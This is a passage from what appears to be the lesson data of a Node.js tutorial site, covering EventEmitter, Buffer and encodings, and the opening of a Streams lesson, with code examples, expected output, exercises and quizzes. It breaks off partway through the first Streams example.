      why: 'You use EventEmitter every day without noticing: <code>server.on(\'request\')</code>, <code>stream.on(\'data\')</code>, <code>child.on(\'exit\')</code>. Misunderstand it and you get real production bugs: a process that crashes on an unhandled <code>\'error\'</code> event, a memory leak from listeners added per request, or code that assumes <code>emit()</code> is asynchronous when it is not.',
      analogy: { e: '📻', t: 'An EventEmitter is a radio station. It broadcasts on named channels (“placed”, “error”). Anyone can tune in with <code>on()</code>. When the station broadcasts, every radio tuned to that channel plays the message <b>right now</b>, one after another — the station waits until the last radio has finished before it moves on.' },
      sections: [
        {
          h: 'on, once, emit — the basics',
          p: '<ul><li><code>emitter.on(name, fn)</code> (alias <code>addListener</code>) — call <code>fn</code> every time <code>name</code> is emitted.</li><li><code>emitter.once(name, fn)</code> — call it the next time only, then remove it.</li><li><code>emitter.emit(name, ...args)</code> — call every listener for <code>name</code> with those arguments. Returns <code>true</code> if there were listeners.</li><li><code>emitter.off(name, fn)</code> (alias <code>removeListener</code>) — remove one listener.</li></ul><p>Notice in the output that <code>emit()</code> runs every listener <b>synchronously</b>, in the order they were added, before the next line runs.</p>',
          code: `const { EventEmitter } = require('node:events');

const orders = new EventEmitter();

orders.on('placed', (order) => console.log('email receipt for', order.id));
orders.on('placed', (order) => console.log('update stock for', order.id));
orders.once('placed', () => console.log('first order of the day!'));

console.log('before emit');
orders.emit('placed', { id: 'A1' });
console.log('after emit');
orders.emit('placed', { id: 'A2' });
console.log(orders.listenerCount('placed'));`,
          out: `before emit
email receipt for A1
update stock for A1
first order of the day!
after emit
email receipt for A2
update stock for A2
2`,
          tip: 'Because <code>emit()</code> is synchronous, a slow listener slows the emitter, and a listener that <b>throws</b> makes <code>emit()</code> throw — the remaining listeners don’t run. Push heavy work out with <code>setImmediate()</code> or a queue.',
        },
        {
          h: 'Listener order and removing listeners',
          p: '<p>Listeners run in registration order. <code>prependListener</code> / <code>prependOnceListener</code> jump the queue. To remove a listener you must pass the <b>same function reference</b> — an inline arrow function can never be removed, because you have no reference to it.</p>',
          code: `const { EventEmitter } = require('node:events');
const bus = new EventEmitter();

function log(x) { console.log('log', x); }
bus.on('msg', log);
bus.prependListener('msg', (x) => console.log('first!', x));
bus.emit('msg', 1);

bus.off('msg', log);            // same reference → removed
bus.emit('msg', 2);

bus.off('msg', () => {});       // a NEW function: removes nothing
console.log(bus.eventNames(), bus.listenerCount('msg'));`,
          out: `first! 1
log 1
first! 2
[ 'msg' ] 1`,
        },
        {
          h: 'The special \'error\' event',
          p: '<p><code>\'error\'</code> is the one event name with built-in behaviour: if you emit <code>\'error\'</code> and <b>nobody is listening</b>, the emitter <b>throws</b> the error. In an async callback that means an uncaught exception, and your process crashes. Every stream, socket and server you create should have an <code>\'error\'</code> listener (or be used with <code>pipeline</code>/<code>await</code>, which attach one for you).</p>',
          code: `const { EventEmitter } = require('node:events');
const conn = new EventEmitter();

try {
  conn.emit('error', new Error('socket hang up'));   // no listener → throws
} catch (err) {
  console.log('thrown:', err.message);
}

conn.on('error', (err) => console.log('handled:', err.message));
conn.emit('error', new Error('socket hang up'));     // now just a normal event

console.log(conn.emit('nobody-listens'));            // other events: just returns false`,
          out: `thrown: socket hang up
handled: socket hang up
false`,
          tip: 'An <code>async</code> listener that rejects is <b>not</b> routed to <code>\'error\'</code> by default — it becomes an unhandled rejection. Create the emitter with <code>new EventEmitter({ captureRejections: true })</code> to forward those rejections to the <code>\'error\'</code> event.',
        },
        {
          h: 'The MaxListeners warning: Node’s leak detector',
          p: '<p>By default, adding an 11th listener for the same event on one emitter prints:</p><p><code>MaxListenersExceededWarning: Possible EventEmitter memory leak detected. 11 tick listeners added to [EventEmitter]. MaxListeners is 10.</code></p><p>It’s only a warning — nothing is blocked — but it almost always means a real leak: code that adds a listener <b>per request</b> to a long-lived object (a DB pool, <code>process</code>, a shared socket) and never removes it. Each listener keeps its closure (and everything it references) alive forever.</p>',
          code: `const { EventEmitter } = require('node:events');
const pool = new EventEmitter();     // imagine a long-lived DB pool

// ❌ BUG: every request adds a listener that is never removed
function handleRequest(req) {
  pool.on('reconnect', () => console.log('retry for', req.id));
}

// ✅ FIX: use once(), or remove the listener when the request finishes
function handleRequestFixed(req, res) {
  const onReconnect = () => console.log('retry for', req.id);
  pool.on('reconnect', onReconnect);
  res.on('close', () => pool.off('reconnect', onReconnect));
}

// only if you truly need many listeners (e.g. a fan-out hub):
pool.setMaxListeners(50);            // 0 = unlimited (hides real leaks — avoid)`,
          tip: 'Run with <code>node --trace-warnings app.js</code> to get a stack trace showing <b>where</b> the 11th listener was added.',
        },
        {
          h: 'events.once(): wait for an event with await',
          p: '<p><code>events.once(emitter, name)</code> returns a <b>promise</b> that resolves with an <b>array</b> of the event’s arguments. It also <b>rejects</b> if <code>\'error\'</code> is emitted first, and it accepts an <code>AbortSignal</code> so you can add a timeout. Perfect for “wait until the server is listening” or “wait until the DB says ready”.</p>',
          code: `import { EventEmitter, once } from 'node:events';

const db = new EventEmitter();
setTimeout(() => db.emit('ready', 'postgres://localhost/shop'), 50);

const [url] = await once(db, 'ready');     // resolves with the args array
console.log('connected to', url);

// rejects if 'error' fires first
const db2 = new EventEmitter();
setTimeout(() => db2.emit('error', new Error('ECONNREFUSED')), 10);
try {
  await once(db2, 'ready');
} catch (err) {
  console.log('failed:', err.message);
}

// cancellable with an AbortSignal (here: a 100 ms deadline)
const db3 = new EventEmitter();
const ac = new AbortController();
const timer = setTimeout(() => ac.abort(), 100);
try {
  await once(db3, 'ready', { signal: ac.signal });
} catch (err) {
  console.log(err.name);
} finally {
  clearTimeout(timer);
}`,
          lang: 'mjs',
          out: `connected to postgres://localhost/shop
failed: ECONNREFUSED
AbortError`,
          tip: 'Watch out with <code>AbortSignal.timeout(ms)</code> here: its timer does not keep the process alive. If nothing else is pending, Node exits with “unsettled top-level await” instead of waiting for the timeout.',
        },
        {
          h: 'events.on(): consume events as an async iterator',
          p: '<p><code>events.on(emitter, name)</code> turns a stream of events into an <b>async iterator</b> you can loop over with <code>for await</code>. Events that arrive while your loop body is busy are <b>buffered</b>, so you process them one at a time, in order. Stop the loop with <code>break</code> or an <code>AbortSignal</code>.</p>',
          code: `import { EventEmitter, on } from 'node:events';

const queue = new EventEmitter();
const ac = new AbortController();

setTimeout(() => {
  queue.emit('job', { id: 1, type: 'resize' });
  queue.emit('job', { id: 2, type: 'email' });     // buffered until the loop asks
  queue.emit('job', { id: 3, type: 'stop' });
}, 10);

try {
  for await (const [job] of on(queue, 'job', { signal: ac.signal })) {
    console.log('processing', job.id, job.type);
    if (job.type === 'stop') ac.abort();
  }
} catch (err) {
  if (err.name !== 'AbortError') throw err;
}
console.log('worker stopped');`,
          lang: 'mjs',
          out: `processing 1 resize
processing 2 email
processing 3 stop
worker stopped`,
          tip: 'The buffer is unbounded: if events arrive faster than you process them, memory grows. For real job queues, use a stream with backpressure or a proper queue.',
        },
        {
          h: 'Extending EventEmitter in your own classes',
          p: '<p>Subclass <code>EventEmitter</code> when an object has a <b>lifecycle</b> or <b>progress</b> others care about: an uploader, a connection, a job runner. Emit events at each step; callers subscribe to only the ones they need.</p>',
          code: `const { EventEmitter } = require('node:events');

class Uploader extends EventEmitter {
  async upload(file) {
    this.emit('start', file.name);
    for (let pct = 50; pct <= 100; pct += 50) {
      await new Promise((r) => setTimeout(r, 10));   // pretend network I/O
      this.emit('progress', file.name, pct);
    }
    this.emit('done', file.name);
  }
}

const up = new Uploader();
up.on('start', (name) => console.log('start', name));
up.on('progress', (name, pct) => console.log(name, pct + '%'));
up.on('done', (name) => console.log('done', name));
up.upload({ name: 'avatar.png' });`,
          out: `start avatar.png
avatar.png 50%
avatar.png 100%
done avatar.png`,
          tip: 'Inside a regular <code>function</code> listener, <code>this</code> is the emitter. Inside an arrow function it is not — arrows don’t rebind <code>this</code>.',
        },
        {
          h: 'EventTarget and AbortSignal in Node',
          p: '<p>Node also has the browser-standard <code>EventTarget</code> / <code>Event</code> / <code>CustomEvent</code> (that’s what <code>AbortSignal</code> is). Differences from EventEmitter: listeners receive an <b>Event object</b>, there is no special <code>\'error\'</code> behaviour, and <code>addEventListener</code> accepts <code>{ once, signal }</code> — aborting the signal removes the listener. That signal option is the cleanest way to remove many listeners at once.</p>',
          code: `const target = new EventTarget();
const ac = new AbortController();

target.addEventListener('ping', (ev) => console.log('got', ev.type, ev.detail), { signal: ac.signal });
target.dispatchEvent(new CustomEvent('ping', { detail: 42 }));

ac.abort();                                       // removes the listener
target.dispatchEvent(new CustomEvent('ping', { detail: 43 }));
console.log('end');`,
          out: `got ping 42
end`,
        },
        {
          h: 'Events or promises?',
          p: '<table class="cmp-table"><tr><th>Use a promise / async function when…</th><th>Use events when…</th></tr><tr><td>Something happens <b>once</b> and produces one result (a query, an HTTP call)</td><td>Something happens <b>many times</b> (requests, data chunks, messages)</td></tr><tr><td>There is exactly one consumer</td><td>Several independent parts want to react</td></tr><tr><td>You want errors to flow through <code>try/catch</code></td><td>You model a lifecycle: connect → ready → error → close</td></tr></table><p>Bridge them when needed: <code>events.once()</code> turns an event into a promise, <code>events.on()</code> turns an event stream into an async iterator. For high-volume data with flow control, use <b>streams</b> — they are EventEmitters with backpressure built in.</p>',
        },
      ],
      widget: 'emitter',
      gotchas: [
        '<code>emit()</code> is <b>synchronous</b>. Listeners run before <code>emit()</code> returns, in registration order. It is not a way to “defer” work.',
        'Emitting <code>\'error\'</code> with no listener <b>throws</b> — in async code that crashes the process. Always attach an <code>\'error\'</code> handler to streams, sockets and servers.',
        'A listener that throws stops <code>emit()</code>: later listeners are skipped and the exception goes to whoever called <code>emit()</code>.',
        '<code>off(name, () =&gt; {})</code> removes nothing — removal needs the exact same function reference. Keep a reference, use <code>once()</code>, or use an <code>AbortSignal</code> with EventTarget.',
        'The MaxListenersExceededWarning is a leak <b>symptom</b>. Raising the limit or setting it to 0 hides the bug instead of fixing it.',
        'Async listeners’ rejections are not caught by the emitter unless you enable <code>captureRejections: true</code>.',
        '<code>events.once()</code> resolves with an <b>array</b> of arguments: write <code>const [value] = await once(e, \'x\')</code>.',
      ],
      tryit: [
        { task: 'Build a <code>JobQueue</code> class extending EventEmitter with <code>add(job)</code>. It should emit <code>\'added\'</code> immediately and <code>\'processed\'</code> 50 ms later. Log both events.', sol: `const { EventEmitter } = require('node:events');

class JobQueue extends EventEmitter {
  add(job) {
    this.emit('added', job);
    setTimeout(() => this.emit('processed', job), 50);
  }
}
const q = new JobQueue();
q.on('added', (j) => console.log('added', j.id));
q.on('processed', (j) => console.log('processed', j.id));
q.add({ id: 1 });` },
        { task: 'Wait for an HTTP server to start listening using <code>events.once</code>, then print the port.', hint: '<code>server.listen(0)</code> picks a free port; <code>server.address().port</code> tells you which.', sol: `import http from 'node:http';
import { once } from 'node:events';

const server = http.createServer((req, res) => res.end('ok'));
server.listen(0);
await once(server, 'listening');
console.log('listening on', server.address().port);
server.close();`, lang: 'mjs' },
        { task: 'Reproduce the MaxListenersExceededWarning, then fix the code so each “request” cleans up its listener.', sol: `const { EventEmitter } = require('node:events');
const pool = new EventEmitter();

function handle(id) {
  const onDown = () => console.log('request', id, 'saw pool down');
  pool.on('down', onDown);
  return () => pool.off('down', onDown);     // cleanup function
}

for (let i = 0; i < 20; i++) {
  const cleanup = handle(i);
  cleanup();                                   // request finished
}
console.log(pool.listenerCount('down'));       // 0 — no warning` },
        { task: 'Process the first three <code>\'tick\'</code> events from an emitter with <code>for await</code> and <code>events.on</code>, then exit the loop.', sol: `import { EventEmitter, on } from 'node:events';

const clock = new EventEmitter();
let n = 0;
const t = setInterval(() => clock.emit('tick', ++n), 10);

let seen = 0;
for await (const [value] of on(clock, 'tick')) {
  console.log('tick', value);
  if (++seen === 3) break;                     // break removes the listener
}
clearInterval(t);`, lang: 'mjs' },
      ],
      quiz: [
        { q: 'What prints? <code>e.on(\'x\', () =&gt; console.log(\'A\')); console.log(\'B\'); e.emit(\'x\'); console.log(\'C\');</code>', opts: ['B C A', 'B A C', 'A B C', 'B C, then A on the next tick'], a: 1, why: 'emit() calls listeners synchronously, so A prints during emit(), between B and C.' },
        { q: 'What happens when you <code>emit(\'error\', err)</code> on an emitter with no <code>\'error\'</code> listener?', opts: ['Nothing; it returns false', 'The error is logged as a warning', 'emit() throws err', 'The event is queued until a listener is added'], a: 2, why: '\'error\' is special: with no listener, EventEmitter throws the error, which usually crashes the process.' },
        { q: 'You see “MaxListenersExceededWarning: 11 close listeners added”. What is the most likely cause?', opts: ['Too much traffic', 'Code adds a listener on a long-lived object per request and never removes it', 'Node’s limit of 10 events per emitter', 'A slow listener'], a: 1, why: 'The warning fires when one event on one emitter gets more than 10 listeners — the classic per-request listener leak.' },
        { q: 'What does <code>await events.once(server, \'listening\')</code> resolve with?', opts: ['undefined', 'The server', 'An array of the arguments passed to emit()', 'A boolean'], a: 2, why: 'events.once resolves with an array of the event arguments (empty for \'listening\').' },
        { q: 'Which call removes a listener added with <code>e.on(\'data\', (d) =&gt; save(d))</code>?', opts: ['e.off(\'data\', (d) =&gt; save(d))', 'e.off(\'data\', save)', 'None of these — you never kept a reference to that arrow function', 'e.off(\'data\')'], a: 2, why: 'Removal compares function references. A new arrow function, or save itself, is a different function. Only removeAllListeners(\'data\') would remove it — along with everyone else’s.' },
        { q: 'An <code>async</code> listener throws. With a default EventEmitter, what happens?', opts: ['The \'error\' event fires', 'emit() throws', 'An unhandled promise rejection', 'It is silently ignored'], a: 2, why: 'The listener returns a rejected promise that nobody awaits. Only with captureRejections: true is it forwarded to \'error\'.' },
      ],
      keywords: ['EventEmitter', 'emit', 'on / once / off', 'listener', '\'error\' event', 'MaxListenersExceededWarning', 'events.once', 'events.on', 'captureRejections', 'EventTarget', 'AbortSignal'],
      docs: [
        ['Events — Node.js docs', 'https://nodejs.org/api/events.html'],
        ['events.once()', 'https://nodejs.org/api/events.html#eventsonceemitter-name-options'],
        ['EventTarget and Event API', 'https://nodejs.org/api/events.html#eventtarget-and-event-api'],
        ['MDN: EventTarget', 'https://developer.mozilla.org/en-US/docs/Web/API/EventTarget'],
      ],
      related: ['streams', 'callbacks', 'promises', 'cancellation', 'event-loop'],
    },

    // ───────────────────────────── buffers ─────────────────────────────

    {
      id: 'buffers',
      stage: 'core',
      level: 2,
      e: '🧱',
      title: 'Buffer — bytes, encodings and binary data',
      one: 'A <code>Buffer</code> is a fixed-size chunk of raw bytes; you need it whenever data isn’t plain text — files, sockets, images, hashes — and to convert correctly between bytes and strings.',
      why: 'Every file read, network packet and crypto hash arrives as bytes. Confuse bytes with characters and you ship real bugs: a <code>Content-Length</code> that’s wrong for emoji, a base64 token that breaks in a URL, “é” turning into <code>�</code> when a chunk splits a character, or a slice that silently modifies the original data.',
      analogy: { e: '🥚', t: 'A Buffer is an egg carton with a fixed number of slots, each holding a number from 0 to 255. Text is a recipe written in some language (an encoding like UTF-8) about how to fill the slots. Some letters need one slot; an emoji needs four.' },
      sections: [
        {
          h: 'What a Buffer actually is',
          p: '<ul><li><code>Buffer</code> is a subclass of <code>Uint8Array</code>: an array of bytes (0–255) with a fixed length.</li><li>Its memory lives <b>outside the V8 JavaScript heap</b> (it shows up as <code>external</code> / <code>arrayBuffers</code> in <code>process.memoryUsage()</code>), so large binary data doesn’t bloat the garbage-collected heap.</li><li>It is a global — no import needed — though <code>import { Buffer } from \'node:buffer\'</code> is the explicit form.</li><li>Node’s APIs (fs, net, crypto, zlib) give you Buffers when you don’t ask for a string.</li></ul>',
          code: `const buf = Buffer.from('Hi!', 'utf8');

console.log(buf);                          // shown as hex bytes
console.log(buf.length, buf[0]);            // 3 bytes; 'H' is 72
console.log(buf instanceof Uint8Array);
console.log(buf.toString('utf8'));`,
          out: `<Buffer 48 69 21>
3 72
true
Hi!`,
        },
        {
          h: 'Creating Buffers: from, alloc, allocUnsafe',
          p: '<ul><li><code>Buffer.from(string, encoding)</code> / <code>Buffer.from(array)</code> / <code>Buffer.from(arrayBuffer)</code> — from existing data.</li><li><code>Buffer.alloc(size)</code> — a new buffer <b>filled with zeros</b>. Safe.</li><li><code>Buffer.allocUnsafe(size)</code> — a new buffer <b>not</b> cleared. It’s faster, but may contain <b>old memory</b> from your process: previous requests, tokens, passwords. Only use it when you will overwrite every byte immediately.</li></ul><p>Never use <code>new Buffer(...)</code>: it is deprecated precisely because older versions returned uninitialised memory.</p>',
          code: `console.log(Buffer.alloc(4));                   // zero-filled
console.log(Buffer.alloc(4, 0xff));             // filled with a value
console.log(Buffer.from([1, 2, 300]));          // values are taken mod 256
console.log(Buffer.allocUnsafe(4).length);      // contents unpredictable!

// allocUnsafe is fine ONLY if you overwrite everything right away:
const out = Buffer.allocUnsafe(3);
out.fill(0);
console.log(out);`,
          out: `<Buffer 00 00 00 00>
<Buffer ff ff ff ff>
<Buffer 01 02 2c>
4
<Buffer 00 00 00>`,
        },
        {
          h: 'Encodings: utf8, hex, base64, base64url, latin1',
          p: '<p>An <b>encoding</b> defines how characters map to bytes, or how bytes are written as text. Pass it to <code>Buffer.from(str, enc)</code> and <code>buf.toString(enc)</code>.</p><table class="cmp-table"><tr><th>Encoding</th><th>Use for</th></tr><tr><td><code>utf8</code> (default)</td><td>Normal text. 1–4 bytes per character.</td></tr><tr><td><code>hex</code></td><td>Showing bytes as text: hashes, IDs, debugging. 2 chars per byte.</td></tr><tr><td><code>base64</code></td><td>Binary inside text: email, JSON, data URLs. Uses <code>+ / =</code>.</td></tr><tr><td><code>base64url</code></td><td>Same, but URL-safe: <code>- _</code> and no padding. JWTs, tokens in URLs.</td></tr><tr><td><code>latin1</code></td><td>One byte per char (ISO-8859-1) — legacy protocols/files.</td></tr></table>',
          code: `const bytes = Buffer.from([0xfb, 0xff, 0xbf]);
console.log(bytes.toString('hex'));
console.log(bytes.toString('base64'));       // + and / are unsafe in URLs
console.log(bytes.toString('base64url'));    // URL-safe alphabet, no '=' padding

console.log(Buffer.from('486921', 'hex').toString());
console.log(Buffer.from('SGkh', 'base64').toString());

console.log(Buffer.from('café', 'latin1'));  // é = 1 byte
console.log(Buffer.from('café'));            // é = 2 bytes in UTF-8`,
          out: `fbffbf
+/+/
-_-_
Hi!
Hi!
<Buffer 63 61 66 e9>
<Buffer 63 61 66 c3 a9>`,
          tip: '<code>Buffer.from(str, \'base64\')</code> accepts both base64 and base64url input, and silently skips invalid characters — it does not validate. Check the format yourself if it matters.',
        },
        {
          h: 'Bytes vs characters: byteLength vs length',
          p: '<p><code>str.length</code> counts <b>UTF-16 code units</b> (what JavaScript strings use internally). <code>Buffer.byteLength(str)</code> counts <b>UTF-8 bytes</b> — what actually goes over the wire or onto disk. They differ for anything beyond ASCII. An emoji like 👋 is 2 code units and 4 bytes.</p>',
          code: `const s = 'héllo 👋';

console.log(s.length);               // UTF-16 code units
console.log([...s].length);          // code points ("characters")
console.log(Buffer.byteLength(s));   // UTF-8 bytes
console.log(Buffer.from(s));`,
          out: `8
7
11
<Buffer 68 c3 a9 6c 6c 6f 20 f0 9f 91 8b>`,
          tip: 'Setting <code>Content-Length</code> by hand? Use <code>Buffer.byteLength(body)</code>, never <code>body.length</code>. A wrong length truncates the response or hangs the client.',
        },
        {
          h: 'Slicing shares memory: subarray vs copy',
          p: '<p><code>buf.subarray(start, end)</code> returns a <b>view</b> on the same memory — no copy. Changing the view changes the original, and a small view keeps the whole big buffer alive. To get an independent copy, use <code>Buffer.from(view)</code> or <code>Uint8Array.prototype.slice</code>.</p><p><code>Buffer.concat([a, b])</code> joins buffers into a <b>new</b> one — the standard way to assemble chunks.</p>',
          code: `const buf = Buffer.from('hello world');

const view = buf.subarray(0, 5);     // no copy — same memory
view[0] = 0x48;                       // 'H'
console.log(buf.toString());          // the original changed too!

const copy = Buffer.from(buf.subarray(6));   // a real copy
copy[0] = 0x57;                               // 'W'
console.log(buf.toString(), '|', copy.toString());

console.log(Buffer.concat([Buffer.from('ab'), Buffer.from('cd')]).toString());`,
          out: `Hello world
Hello world | World
abcd`,
          tip: '<code>buf.slice()</code> on a Buffer also shares memory (unlike <code>Array.prototype.slice</code> and <code>Uint8Array.prototype.slice</code>, which copy). It is deprecated in the docs for that confusion — use <code>subarray</code> so the intent is obvious.',
        },
        {
          h: 'Reading and writing numbers in binary formats',
          p: '<p>Binary protocols and file formats (PNG headers, WebSocket frames, database wire protocols) store integers in fixed sizes and a specific <b>byte order</b>: big-endian (BE, most significant byte first — “network order”) or little-endian (LE). Buffer has a read/write method for each combination.</p>',
          code: `// A tiny header: 4-byte magic, 2-byte version, 4-byte length (big-endian)
const header = Buffer.alloc(10);
header.write('NODE', 0, 'ascii');
header.writeUInt16BE(3, 4);
header.writeUInt32BE(1_048_576, 6);
console.log(header);

console.log(header.toString('ascii', 0, 4));
console.log(header.readUInt16BE(4));
console.log(header.readUInt32BE(6));
console.log(header.readUInt32LE(6));      // wrong byte order = wrong number`,
          out: `<Buffer 4e 4f 44 45 00 03 00 10 00 00>
NODE
3
1048576
4096`,
          tip: 'Reading past the end throws <code>ERR_OUT_OF_RANGE</code> — check <code>buf.length</code> before parsing untrusted input. For 64-bit values use <code>readBigUInt64BE</code>, which returns a <code>BigInt</code>.',
        },
        {
          h: 'TextEncoder and TextDecoder (the web-standard way)',
          p: '<p><code>TextEncoder</code> / <code>TextDecoder</code> are globals in Node and browsers. They convert between strings and <code>Uint8Array</code> (UTF-8). Use them in code that should run in both places; use Buffer when you need Node features like hex/base64 or <code>readUInt32BE</code>. A Buffer <i>is</i> a Uint8Array, so you can pass it to <code>TextDecoder</code> directly.</p>',
          code: `const enc = new TextEncoder();
const bytes = enc.encode('naïve');
console.log(bytes);
console.log(new TextDecoder().decode(bytes));
console.log(new TextDecoder().decode(Buffer.from('works with Buffers too')));`,
          out: `Uint8Array(6) [ 110, 97, 195, 175, 118, 101 ]
naïve
works with Buffers too`,
        },
        {
          h: 'Characters split across chunks',
          p: '<p>Streams deliver data in arbitrary chunks, and a chunk boundary can land <b>in the middle</b> of a multi-byte character. Calling <code>chunk.toString()</code> on each piece then produces replacement characters (<code>�</code>). Fixes:</p><ul><li><code>StringDecoder</code> holds back incomplete bytes until the rest arrives.</li><li><code>readable.setEncoding(\'utf8\')</code> does the same for a stream (it uses StringDecoder internally).</li><li><code>new TextDecoder().decode(chunk, { stream: true })</code> is the web-standard version.</li><li>Or collect all Buffers and <code>Buffer.concat()</code> them before decoding.</li></ul>',
          code: `const { StringDecoder } = require('node:string_decoder');

const bytes = Buffer.from('€5');          // € is 3 bytes: e2 82 ac
const chunk1 = bytes.subarray(0, 2);      // the stream splits mid-character
const chunk2 = bytes.subarray(2);

console.log(chunk1.toString() + chunk2.toString());   // naive: broken

const decoder = new StringDecoder('utf8');
console.log(decoder.write(chunk1) + decoder.write(chunk2) + decoder.end());`,
          out: `��5
€5`,
          tip: 'The classic bug: <code>let body = \'\'; req.on(\'data\', (c) =&gt; body += c)</code>. String concatenation calls <code>toString()</code> per chunk, so non-ASCII text can get corrupted. Use <code>req.setEncoding(\'utf8\')</code> or collect Buffers and concat.',
        },
      ],
      gotchas: [
        '<code>str.length</code> is not the byte size. <code>\'👋\'.length</code> is 2 but it is 4 bytes in UTF-8 — use <code>Buffer.byteLength()</code> for headers and size limits.',
        '<code>subarray()</code> (and Buffer’s <code>slice()</code>) share memory with the original: writes show through, and a tiny view keeps a huge buffer from being garbage-collected.',
        '<code>Buffer.allocUnsafe()</code> can expose old process memory (secrets!) if you send it before overwriting every byte. Default to <code>Buffer.alloc()</code>.',
        'Converting each stream chunk to a string separately corrupts characters split between chunks — use <code>setEncoding</code>, <code>StringDecoder</code> or concat first.',
        '<code>base64</code> uses <code>+</code> and <code>/</code>, which break in URLs and filenames. Use <code>base64url</code> for tokens.',
        '<code>Buffer.from([256])</code> is <code>&lt;Buffer 00&gt;</code> — values wrap modulo 256 with no error.',
        '<code>buf1 === buf2</code> compares identity. Use <code>buf1.equals(buf2)</code> for content (and <code>crypto.timingSafeEqual</code> for secrets).',
      ],
      tryit: [
        { task: 'Write <code>truncateBytes(str, maxBytes)</code> that cuts a string to at most <code>maxBytes</code> UTF-8 bytes <b>without</b> splitting a character. Test with <code>\'café 👋 ok\'</code> and 7.', hint: 'Iterate over <code>[...str]</code> (code points) and add up <code>Buffer.byteLength</code> of each.', sol: `function truncateBytes(str, maxBytes) {
  let out = '', size = 0;
  for (const ch of str) {
    const n = Buffer.byteLength(ch);
    if (size + n > maxBytes) break;
    out += ch; size += n;
  }
  return out;
}
console.log(JSON.stringify(truncateBytes('café 👋 ok', 7)));   // "café " (6 bytes)` },
        { task: 'Generate a random 24-byte token and print it as hex, base64 and base64url. Notice the lengths.', sol: `const { randomBytes } = require('node:crypto');
const t = randomBytes(24);
console.log(t.toString('hex').length, t.toString('hex'));        // 48 chars
console.log(t.toString('base64').length, t.toString('base64'));  // 32 chars
console.log(t.toString('base64url'));                            // URL-safe` },
        { task: 'Check whether a file is a PNG by reading its first 8 bytes and comparing them to the PNG signature <code>89 50 4E 47 0D 0A 1A 0A</code>.', sol: `import { open } from 'node:fs/promises';

const PNG = Buffer.from('89504e470d0a1a0a', 'hex');
async function isPng(file) {
  const fh = await open(file);
  try {
    const head = Buffer.alloc(8);
    const { bytesRead } = await fh.read(head, 0, 8, 0);
    return bytesRead === 8 && head.equals(PNG);
  } finally {
    await fh.close();
  }
}
console.log(await isPng(process.argv[2]));`, lang: 'mjs' },
        { task: 'Decode a list of chunks that splits the word “naïve” in the middle of “ï” using <code>TextDecoder</code> with <code>{ stream: true }</code>.', sol: `const bytes = Buffer.from('naïve');            // ï is 2 bytes (c3 af)
const chunks = [bytes.subarray(0, 3), bytes.subarray(3)];
const dec = new TextDecoder();
let text = '';
for (const c of chunks) text += dec.decode(c, { stream: true });
text += dec.decode();                           // flush
console.log(text);                              // naïve` },
      ],
      quiz: [
        { q: 'What is <code>Buffer.byteLength(\'👋\')</code>?', opts: ['1', '2', '4', '8'], a: 2, why: 'The emoji is a single code point above U+FFFF; UTF-8 encodes it in 4 bytes. Its JS string length is 2 (a surrogate pair).' },
        { q: 'Why is <code>Buffer.allocUnsafe()</code> “unsafe”?', opts: ['It can crash the process', 'Its memory isn’t zeroed and may contain old data from your process', 'It lives on the V8 heap', 'It can’t be garbage-collected'], a: 1, why: 'allocUnsafe skips zero-filling for speed, so the bytes may hold whatever was there before — possibly secrets.' },
        { q: '<code>const v = buf.subarray(0, 2); v[0] = 0;</code> What happens to <code>buf[0]</code>?', opts: ['Unchanged — subarray copies', 'It becomes 0 too — the view shares memory', 'It throws', 'It becomes undefined'], a: 1, why: 'subarray returns a view on the same underlying memory, so writes are visible through both.' },
        { q: 'Which encoding should you use for a token placed in a URL query string?', opts: ['base64', 'base64url', 'latin1', 'utf16le'], a: 1, why: 'base64url replaces + and / with - and _ and drops padding, so it needs no escaping in URLs.' },
        { q: 'A server builds the request body with <code>body += chunk</code> and some users’ names arrive as <code>Jos�</code>. Why?', opts: ['The client sent latin1', 'A multi-byte character was split across two chunks and each chunk was decoded separately', 'JSON.parse cannot handle accents', 'The socket dropped bytes'], a: 1, why: 'Each chunk is converted to a string on its own; an incomplete UTF-8 sequence at a chunk edge becomes U+FFFD. Use setEncoding(\'utf8\') or concat Buffers first.' },
        { q: 'Where is the memory of a large Buffer allocated?', opts: ['On the V8 JavaScript heap like normal objects', 'Outside the V8 heap (reported as external/arrayBuffers memory)', 'On disk', 'In the libuv thread pool'], a: 1, why: 'Buffer data is backed by an ArrayBuffer whose storage lives outside the JS heap; only the small JS wrapper object is on the heap.' },
      ],
      keywords: ['Buffer', 'Uint8Array', 'encoding', 'UTF-8', 'base64url', 'hex', 'byteLength', 'subarray', 'allocUnsafe', 'endianness', 'StringDecoder', 'TextDecoder'],
      docs: [
        ['Buffer — Node.js docs', 'https://nodejs.org/api/buffer.html'],
        ['String decoder — Node.js docs', 'https://nodejs.org/api/string_decoder.html'],
        ['MDN: TextDecoder', 'https://developer.mozilla.org/en-US/docs/Web/API/TextDecoder'],
        ['MDN: Uint8Array', 'https://developer.mozilla.org/en-US/docs/Web/JavaScript/Reference/Global_Objects/Uint8Array'],
      ],
      related: ['streams', 'fs', 'crypto', 'v8-memory'],
    },

    // ───────────────────────────── streams ─────────────────────────────

    {
      id: 'streams',
      stage: 'core',
      level: 2,
      e: '🌊',
      title: 'Streams — processing data piece by piece',
      one: 'Streams move data in small chunks instead of all at once, so Node can handle huge files and endless network traffic with tiny, constant memory — and backpressure keeps fast producers from drowning slow consumers.',
      why: 'HTTP requests and responses, files, sockets, gzip, child process I/O — they are all streams. Use them well and a 512 MB container can export a 20 GB CSV. Use them badly and you get the classic production failures: out-of-memory crashes from <code>readFile</code> on big uploads, memory that climbs because nobody respected <code>write()</code> returning <code>false</code>, and leaked file descriptors because <code>.pipe()</code> didn’t clean up after an error.',
      analogy: { e: '🚰', t: 'Reading a whole file is filling a bathtub before you can use any water. A stream is a garden hose: water flows as soon as you open the tap, and the hose only ever holds a little. Backpressure is the nozzle — when you squeeze it shut, pressure builds back up the hose and the tap slows down instead of the hose bursting.' },
      sections: [
        {
          h: 'Why streams: memory and time-to-first-byte',
          p: '<p><code>readFile</code> loads the <b>entire</b> file into one Buffer before you can touch byte one. For a 2 GB log that’s 2 GB of RAM per request — and <code>fs.readFile</code> refuses files over 2 GiB outright (<code>ERR_FS_FILE_TOO_LARGE</code>). A stream reads ~64 KB at a time, hands each chunk to you, and reuses memory. The client also starts receiving data immediately instead of after the whole file is loaded.</p>',
          code: `import http from 'node:http';
import { readFile } from 'node:fs/promises';
import { createReadStream } from 'node:fs';
import { pipeline } from 'node:stream/promises';

http.createServer(async (req, res) => {
  if (req.url === '/bad') {
    // ❌ 2 GB in memory per request; 10 concurrent downloads = 20 GB
    res.end(await readFile('export.csv'));
